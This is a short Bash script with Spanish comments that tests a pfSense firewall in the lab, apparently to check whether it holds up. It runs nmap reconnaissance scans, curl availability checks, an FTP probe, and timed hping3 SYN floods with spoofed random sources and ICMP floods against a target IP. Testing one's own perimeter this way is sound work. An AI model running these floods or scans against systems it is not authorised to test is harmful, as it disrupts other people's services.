#!/usr/bin/env bash
# Pruebas de validación del perímetro con pfSense.
# Ejecutar SOLO contra máquinas de tu propio laboratorio.
# Uso: sudo ./pruebas-ataque.sh [IP_OBJETIVO]

TARGET="${1:-192.168.20.10}"

echo "== 1. Reconocimiento: servicios, versiones y SO"
nmap -sS -sV -O "$TARGET"

echo "== 2. Disponibilidad del sitio web"
curl -m 5 "http://$TARGET"

echo "== 3. SYN flood al puerto 80 con IP de origen aleatorias (spoofing)"
echo "   Ctrl+C para detener"
timeout 30 hping3 -S -p 80 --flood --rand-source "$TARGET"

echo "== 4. ICMP flood"
timeout 15 hping3 --icmp --flood "$TARGET"

echo "== 5. Disponibilidad tras el ataque"
curl -m 5 "http://$TARGET"

echo "== 6. Servicio FTP (debe estar filtrado)"
timeout 10 ftp "$TARGET"

echo "== 7. Superficie expuesta tras el filtrado"
nmap -sS -sV "$TARGET"
